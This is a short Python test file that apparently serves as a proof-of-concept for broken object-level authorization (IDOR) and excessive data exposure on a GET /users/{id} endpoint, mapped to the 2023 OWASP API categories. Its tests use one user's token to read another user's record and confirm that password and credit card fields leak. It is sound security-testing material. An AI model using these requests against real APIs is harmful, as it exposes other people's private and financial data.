"""
Exploit: IDOR (Broken Object Level Authorization) + Excessive Data Exposure
Endpoint: GET /users/{id}
OWASP: API1:2023 BOLA, API3:2023 BOPLA
"""
import requests


def test_idor_alice_can_read_bob(api, alice_token):
    """Alice (id=1) should NOT be able to read bob (id=2)."""
    r = requests.get(
        f"{api}/users/2",
        headers={"Authorization": f"Bearer {alice_token}"},
        timeout=5,
    )
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["username"] == "bob"          # VULN confirmed: cross-user read
    print("\n[!] IDOR confirmed - alice read bob's row")


def test_excessive_data_exposure(api, alice_token):
    """The response should not contain password or credit_card."""
    r = requests.get(
        f"{api}/users/1",
        headers={"Authorization": f"Bearer {alice_token}"},
        timeout=5,
    )
    body = r.json()
    assert "password" in body, "expected password field to leak"
    assert "credit_card" in body, "expected credit_card field to leak"
    print("\n[!] Data exposure confirmed - password and credit_card leaked")
